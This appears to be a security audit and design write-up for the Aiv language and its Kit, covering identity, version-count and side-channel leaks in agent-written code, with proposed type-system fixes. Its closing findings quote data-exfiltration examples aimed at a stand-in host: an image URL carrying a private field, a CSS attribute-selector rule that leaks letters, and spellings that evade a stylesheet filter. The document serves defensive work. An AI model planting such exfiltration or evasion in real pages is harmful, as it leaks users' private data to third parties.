A program can store who acts, as in `Order(.., by: ctx.actor)`, and a form can show that field to the staff. We tried it with the shop of the [guide](../guide/pages/several-kinds.md), a customer called `ana` and twelve invented names. Whoever owned the shop read the reference in the order, computed one digest for each name and had the customer.

The guide said that a reference is no name, and among the known limits that somebody with a list of names could find out whose it is. An author had to remember not to show the field. Neither the compiler nor the host looked at it.

Now the reference comes from a key that only the service has, and the same twelve names lead to nobody. Two services with the same names have different references. The key stays the same for as long as the namespace lives, also after a leak, because with another one the author of an old record would count as somebody else and could approve their own work. The tests are `a_person_has_another_reference_in_each_record` and the [model of the publications](../../tools/cli/tests/fixtures/access_host.escript).

**What Aiv could do.** The reference is a `String`, so a program can still show it, and a reader still learns which changes come from one person. With a type of its own, which can only be compared, the compiler could refuse to put it into a field that others read. Nobody has built that.

## A name that somebody else gets

| Id | What was wrong | Why no test showed it |
|---|---|---|
| M8 | The number of a person in every table, the references to them and the ids of their requests were made from their name. Whoever got the name later was that person | A test asked for it: with a new token for the same name the records had to be there again. No test gave the name to somebody else |

We tried it with the tasks of the examples. Ana wrote a record with a private note. The operator removed her token when she left and added one for a new colleague, who was called ana too. The colleague read the note. When they sent a request that Ana had sent before, the service answered that it was done already.

The guide said that a name is permanent and that nobody else may get a used one. Only the operator could keep that rule, and `aivk people add` did not say that the name had records. An old version of a record also told whoever had the keys, for as long as it existed, whether a certain name had written it.

Now a person is 16 random bytes. Every table has these and no name, not even an encrypted one. One row has the name, and `aivk people rename` changes it there. The references and the ids come from 16 other bytes in that row. So somebody who gets a free name has nothing of the person before, and `aivk people add` says what a person has if they are there already. The tests are `somebody_gets_another_name_and_keeps_everything`, `a_person_has_another_reference_in_each_record` and `no_other_table_has_the_name_of_a_person_not_even_sealed`.

**What is left.** A service whose people stand in a file has no such row. There the name is still all that says who somebody is, and the operator has to keep the rule.

## What a number and a refusal tell

| Id | What was wrong | Why no test showed it |
|---|---|---|
| M9 | A version had one number for everybody. Whoever read one field of a record saw that another one had changed, how often and when. For a public field that was everybody | The tests asked which fields somebody gets, and compared the number with the one that the table should have |
| M10 | A person has a session and their key was taken away. To the form of somebody else the service answered that it was out of date, and not that they have to sign in. A page that did not ask the service about them was still the one of a person: it had other headers, and for a key that no record can have it said 404 and not 401. The log of the operator got one more line, with a status that no answer had | The tests sent such a cookie with a form of the person themselves, and looked at the words of a page and not at all of the answer |
| M11 | An editor who does not read a field found its length to about a byte, by filling up the others to the limit of a record | The limit was tested with one reader, who sees everything |

[Two services that differ in one datum](../../tools/cli/tests/people_postgres/two.rs) showed the first two. A patient who may read a field of their own record could tell each time that somebody had written a note about them. An editor who sent a change with the number from before was refused for the same reason. For the third one, 16 requests by hand were enough: the longest title that still fitted had 1,048,095 letters beside a short note and 1,048,032 beside a longer one.

Every test had looked at the fields of an answer. The comparison was the first one to look at all of it.

Now each version has a count for everybody without a role, for members, for editors and for the owner. It goes up by one with a change that this reader sees. Whoever changes a record is compared with their own count, so a hidden change is not in their way, and PostgreSQL goes on counting every row. The service looks at the person before it says anything about a form, and once more after a page on which nothing has shown that their key is still there. What somebody does not read counts with its rounded size. The tests are `a_number_counts_what_its_reader_could_see`, `only_a_change_that_somebody_could_see_is_in_the_way`, `what_was_a_draft_begins_with_one_for_everybody` and `a_full_record_tells_only_roughly_how_much_is_hidden` in [numbers.rs](../../tools/cli/tests/people_postgres/numbers.rs), `a_form_adds_a_record_once` in [pages.rs](../../tools/cli/tests/people_postgres/pages.rs) for the key that was taken away, and `just two-check`, which now has none of these in its list of known differences.

**What is left.** Where several people change lists inside one record, or documents, a version still has one number for everybody. Where editors approve a publication, every change counts for them, because an approval is for one version and no other. The length shows roughly, and how long an answer takes says something too. The guide says all of it in [the number of a version](../guide/pages/access-and-roles.md#the-number-of-a-version) and among the [known limits](../guide/pages/trust-and-known-limits.md).

## Where the defects lived

All 17, and those found later in the Kit and in the queue, are in Rust or Erlang. None is in Aiv source. The first in Aiv source are [U1 to U8](#eight-in-the-aiv-ui-library), found in a library after this was written. The five branches added 6,924 lines of Rust and Erlang and 77 lines of Aiv, and reviewers were told to attack the commands, so this does not show that Aiv rows are safe. It does show where the unprotected code is.

Aiv protects application rows. A checker that enforces that protection is ordinary Rust, written by an agent and tested with examples the same agent chose. The released Kit has the same weakness. `T004` promises that a function cannot discard a `Result`. On `fb584f8` three small programs discard one and `aivk check` prints `OK`. Run `sh bench/escapes/replay.sh`. Nobody has attacked the other released checks this way.

## What Aiv could do

An agent author seldom writes a wrong answer for a case it considered. It leaves cases out. Thirteen of the seventeen escapes are a situation, a spelling or an event that the code never mentions. Aiv already makes one omission loud: a `case` must name every constructor. Each proposal extends that to another kind of omission. None is built.

### A wildcard may only refuse

**Evidence.** The six escapes that said yes without looking. In tracked Aiv source the last row is `_ -> tx.Commit` 13 times and `_ -> tx.Reject` 9 times, and `_ -> Ok` 12 times against `_ -> Error` once. In the stored [readings trial](../../bench/readings/README.md) the allowing side of all three open decisions allows through `_ -> True`.

**Proposal.** A type that grants something names its cautious value: `Reject` for a vote, `False` for a permission, `Unknown` for an outcome, `decide` for a repair. A `_` row may return only that value. To grant, name what you grant. `T005` then stops being a special rule for one type. It is this rule applied to `outbound.Outcome`.

**Belongs in.** The language core, because it needs the result type of each row.

**First experiment.** Rewrite the 13 entries that end in `_ -> tx.Commit`. Count the tokens added and the rows where the commit condition had never been written down.

**What could end it.** The rule moves the omission and does not remove it. A forgotten refusal becomes a condition missing from a grant. If authors in a fresh trial answer with `True -> tx.Commit`, the rule only adds a line. The dead-row check built for `reading check` would catch that exact line, because it leaves the `_` row with nothing to decide.

### A value that must be decided cannot be put inside anything

**Evidence.** K1, O2 and T1. Three passes each follow a value by hand: 701 lines for a `Result`, 338 for an outcome, 628 for the actor. Each lost the value in a different shape.

**Proposal.** Move the duty into the type. A type can be declared as one that must be decided. No type variable can stand for it. That single rule forbids tuples, lists, generic helpers, `==` and interpolation, because each is typed with a variable, and the type checker already visits every form of expression. Two more rules complete it: a `case` on such a value needs every row, and a name bound to one must reach its `case` on every path. The [lifetime pass](protocol.md) already compares live handles at branch joins.

For a role carried by ordinary data, such as the actor, use a nominal type and not `String`. Then `ctx.actor != ""` does not type-check, and a record can hold the actor only in a field declared for it. The protocol library already supplies nominal opaque types, and `PII` on an entity field is a role that travels with a value.

**Belongs in.** The language core. The table asks for the core when a property needs type and control-flow information that smaller alternatives cannot preserve. Three Kit passes did not preserve it.

**First experiment.** Apply the rule to `outbound.Outcome` only and replay `bench/escapes/outcome`. Then count how many of the 629 tour inputs would fail if `Result` followed the same rule.

**What could end it.** A `Result` is often stored in a list and handled later. If the count is high, `Result` cannot take the strict rule. Then either `T004` gets a real flow analysis or its promise is reduced to what it checks.

### A verdict says what it examined

**Evidence.** K2, K3, K4 and D3. Also `"ok": true` beside `"checked": false`, and five reports that gave a count of passing tests as evidence for a guarantee the tests did not exercise.

**Proposal.** A Kit answer has three rows: held, with what was examined; broken, with a counterexample; not examined, with the reason. Only the first prints `ok`, and it lists the operations, settings and rows it looked at. `check-rule` moved this way in round two with `not_compared` and `cases: 0`. K4 showed that it was unfinished: `ok: true` was printed beside `cases: 0`. Since round three its report lists the settings it compared and, for each actor comparison, the case that notices each variant. K5 showed what the list still lacked: the conditions that no case reaches. [Closing K5](#closing-k5) added them, and the list is what exposed three weak versions of that fix.

**Belongs in.** The Kit. This is the Kit refusing to turn "I did not look" into "yes", which is the `Unknown` rule applied to its own answers.

**First experiment.** One shared verdict type in the Kit, and one probe per command that gives it nothing to examine.

**What could end it.** If the examined list grows so long that an author stops reading it, it costs tokens and protects nothing. Measure the bytes it adds to each answer.

### A row for what nobody listed, and a trigger that must be left behind

**Evidence.** L1 and O3.

**Proposal.** Every call that leaves Aiv returns a closed list of outcomes that includes the one where nobody knows what happened. `outbound.Outcome` does this for HTTPS. The row worker has four outcomes in the runtime (a value, an exception, killed for time, killed for size) and the template handled two. Second, a rule that fires while a record matches a selector must end with a record that no longer matches. With `on = "stage=Pending"` the Kit can read the stage each settling row returns and refuse one that stays `Pending`.

**Belongs in.** The host for the outcomes, the Kit for the selector check.

**First experiment.** For the two settling operations in `examples/payments`, print the stage each row returns. If every row names a constructor, the check is a lookup.

**What could end it.** Rows that return the record unchanged, or compute the stage through a helper, would make the table mostly "cannot tell".

### Three probes that need no model

**Evidence.** What the reviewers did by hand, at about 159,000 tokens a run, falls into three moves.

1. **Say it another way.** Rewrite a program the check refuses into each equivalent spelling. The verdict must not change.
2. **Give it nothing.** No cases, itself as the baseline, a rule where no row fires. It must not print `ok`.
3. **Take away what it guards.** Delete the comparison or the row the check exists for. It must fail.

**Proposal.** The Kit runs these against its own checks. For pure rows over small types the first move needs no judgement, because `aivk witness` can show that two decisions agree on every input of a bounded signature. A general-purpose language cannot do that, which is the reason to build it here. This is the mechanical half of [Born with an opponent](ideas.md#born-with-an-opponent) and of the roadmap's [attack tickets](roadmap.md#the-kit-directs-the-agent).

**Belongs in.** The Kit.

**First experiment.** Replay the three moves on the commits where the ten escapes of the first two patterns got through.

**What could end it.** If the moves find fewer than five of those ten, they are not worth keeping.

### Write the Kit's decisions as rows

**Evidence.** Several escapes sit in a function that is a decision table in Rust: which action a diagnostic gets, whether an operation needs cases, whether a use of an outcome is allowed. The browser decisions are already compiled from [Aiv](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/packages/ui/src/live.aivl).

**Proposal.** Write the decision core of each new Kit command as Aiv rows. Have two authors write it and compare them with `aivk reading compare`.

**What could end it.** A table shows only the inputs somebody thought of. K4 was a missing input. If two authors both leave it out, the comparison is silent. This is the least proven idea on the page.

## Scores

Each proposal is scored on the escapes it would have stopped. These are estimates from reading each case. Nothing was replayed.

| Proposal | Would have stopped | Count |
|---|---|---|
| A wildcard may only refuse | R2, R4, K3 | 3 |
| A value that must be decided | K1, K2, O2, T1 | 4 |
| A verdict says what it examined | K2, K3, K4, D3 | 4 |
| A row for what nobody listed | L1, O3 | 2 |
| Three probes | K1, K2, K4, D3, D4, O2, T1 | 7 |
| All five together | Every case above | 12 of 17 |

## What none of this would have caught

- **R1 and O1.** Both authors built something outside its layer. A brief that names the capability and the layer, and asks the eight questions first, addresses this. The first brief for O1 passed the roadmap sentence on literally, with its payment example, and the author built the example.
- **R3.** Two writers on one file in Rust. The fix was a lock and a second check.
- **D1 and D2.** A wrong design. After the fix the author's brute-force script found two wrong ranges. A reviewer's separate oracle then agreed with the tool on 325 generated sets. It still could not find D4, because it checked which inputs differ and not how they group into questions.

## What this says about the premise

The premise is that an AI writes all the code and nobody reviews it. In this record the only thing that found defects was another agent with a different task. Two rounds did not produce one clean branch. The third round closed all five, and it cost far less, because the findings of the first two had become inputs that a script replays.

A passing suite written by the author carried no information about these guarantees. The Kit is the largest body of code written that way, and every guarantee Aiv gives an application rests on it. One old check was probed and failed on the first try.

## Next experiment

Make "must be decided" one rule in the type checker for `outbound.Outcome`. Replay the six inputs under `bench/escapes/outcome` and `bench/escapes/result`. Count the tour inputs that the same rule would reject for `Result`. That number decides between a flow analysis for `T004` and a smaller promise.

## Two leaks from a page

A study of the security of Aiv asked on 27 December 2026 what a program that nobody reads can do with a private field. In two programs a page sent one to another site although nobody had pressed anything. The study saw both in a browser with the Kit of `a56cc34a`. No test had asked where the browser of a person sends something.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| B1 | An image whose address holds a private field, as `html.url("https://other.example/p.png?n=" <> notes)` in `html.img` | Wrong model | Fixed |
| B2 | A stylesheet of the project with a rule for each beginning of a field, as `input[value^="B"] { background: url("https://other.example/B.png") }` | Yes without looking | Fixed |

**What the program did.** It wrote a value into a page that this person was allowed to read. No permission was missing, and no effect: a view that puts a text into an address does the same as one that puts it into a paragraph.

**Who learned what.** The site in the address got the notes of a task as soon as their owner opened the page. With the stylesheet it learned how the text of a field begins, also that of a hidden one, and more rules tell more letters. Whoever writes the program chooses the site.

**Why nothing stopped it.** The policy of the host said that images come from anywhere, because it took an image for something that a page shows. A browser also asks for it, and the question goes out with its address. The check of a stylesheet left out every address with a scheme, because it was there to find files that are missing.

**What stops it now.** The policy of each page allows images of its own site and of those that the contract of the pages lists in `img`. The policy is what stops an image, also one whose address comes from data. Where the contract lists a site, the policy allows it to a stylesheet as well, so there the Kit is the only one that stops a rule. It refuses every address in a stylesheet that is no file of `static`. `aivk check` refuses an image of another site in the source, and `aivk judge` and `aivk walk` name one that comes from data in the pages that they compute. These commands find such an image early. None of them can stop one whose address comes from data. A page that `aivk build` writes as a file has no policy, so the build looks at each page that it writes and refuses an image of a site that is not in the list.

**The first reader of stylesheets was easy to pass.** It looked for the letters `url(`, so `\75rl(`, `image-set("...")` and an `@import` behind a comment went by, and a quote in the wrong place hid the rest of the file. The new one splits a file into the tokens of CSS. We mixed 16,000 stylesheets from such pieces and opened them in the browser of the tests. It asked for 5,704 addresses. The new reader had found each of them, and the old one had missed 3,837. The scripts of this comparison are not in the tree. The reader refuses what it cannot tell, such as `image-set(var(--a) 1x)` or a text in a function that it does not know. Of 293 stylesheets of public packages one had something of that kind.

**The test.** `just page-check` opens a page of a real site, with a second listener as the other site. With the Kit of `bed84f5d`, which still calls itself 0.3.0-dev.40, the image and the rule of a stylesheet reach it, and now neither does. The Kit refuses such a rule in a file, so the test puts it into the open page. The refusal has its own test in `tools/cli/tests/pages.rs`. The image of a listed site is shown.

**What is still open.** A site in the list learns whatever stands in the address of an image, and the contract cannot say which fields may stand there. A link takes its address along when somebody presses it. Some browsers look up the name of the site in a link before somebody presses it, and a program can write data into that name. The host asks them not to, with `X-DNS-Prefetch-Control`, and nobody has tried in a browser whether they obey.

## A field that a program hands on

The same study asked what a program can tell people about a field that the form of access keeps from them. The service gives the field to nobody who may not read it. But a program works with whole records, and what it does with them reaches others. We planted 15 such programs into an example. `aivk walk` of 0.3.0-dev.41 accepted all of them and named nothing.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| L1 | A button, an operation or a chain of two acts that copies a private field into one that others read | No question asked | A line of the contracts, not stopped |
| L2 | A rule or an operation that decides by a private field, or says it in the words of its refusal | No question asked | A line of the contracts, not stopped |
| L3 | A button that is there for some values of the field, or that changes one record or another by it | No question asked | A line of the contracts, not stopped |
| L4 | A link, a preview or a picture whose address of another site holds the field | No question asked | A line of the contracts. The picture is stopped, unless the contract lists its site ([B1](#two-leaks-from-a-page)) |

**What the program did.** Nothing that a type or an effect forbids. The owner of a task presses `Mark as seen`, and the act writes the notes into the title. The page of the owner may show the notes, and the title is for members, so each half is right.

**Who learned what.** Whoever reads the field in which the value arrives. Whoever sees that a record changed, because a rule that asks for one word in the notes tells everybody whether it is there. And whoever asks, because they read why the answer is no. The people are easy to overlook: the first version of this check named only the reader with the fewest rights.

**Why nothing stopped it.** The form of access is about what the service gives, and it says nothing about what a program does with a field. No check asked. A person who signs the forms could not see it either, because the program is not in the review.

**What names it now.** When `aivk walk` has gone through the pages, it does the same acts in stores that differ in one field, and compares what everybody gets. One line says who learns the field, by what, and with which two values it showed. This is a help and no wall. A shop hands the lines of a cart to its staff on purpose, and nothing in a run tells that from a leak. So the program stays accepted.

**Only the author heard it.** An approval covers the forms and nothing of the source. So a program could change after somebody had signed, give the notes to more people, and only the agent that wrote it read about that. In a trial one author of five wrote the opposite of what its program did. Now the Kit writes each way as a line of `contracts/learns/`, in the walk, before a review and before `aivk bundle` and `aivk deploy`. The seal covers that file, and so does what `aivk grants` activates. A program that tells somebody more therefore needs what `notes=member` in the form of access needs.

**One line hid another one.** In the prototype a rule refused with `waits for` and the notes. The line about these words took the place of the one about the refusal itself, so nobody read that members learn it too. Now a line gives way only to another one that names all of its readers and tells them as much.

**The test.** `tools/cli/tests/twice.rs` plants each kind of leak and wants its sentence, and wants no line for honest programs that look the same. `tools/cli/tests/twice_sweep.rs` checks the comparison itself. It copies every private field into every other field where the host stores a record, in three programs. Whoever can notice a copy has to stand in a line, and where nobody can there is none. Two faults put into the comparison make this check fail. In `tools/cli/tests/project_seal.rs` an old signature stops to count when a page starts to send a field to a map, and in `tools/cli/tests/people_postgres/service.rs` a service refuses every request until somebody has activated its forms again.

**What is still open.** No line proves nothing. `aivk serve` starts a program from its source and does not look at it. A decision by a text that stands nowhere in the source goes by, and one by two hidden fields together. The guide has [the whole list](../guide/pages/walking-through-a-site.md#what-it-does-not-reach).
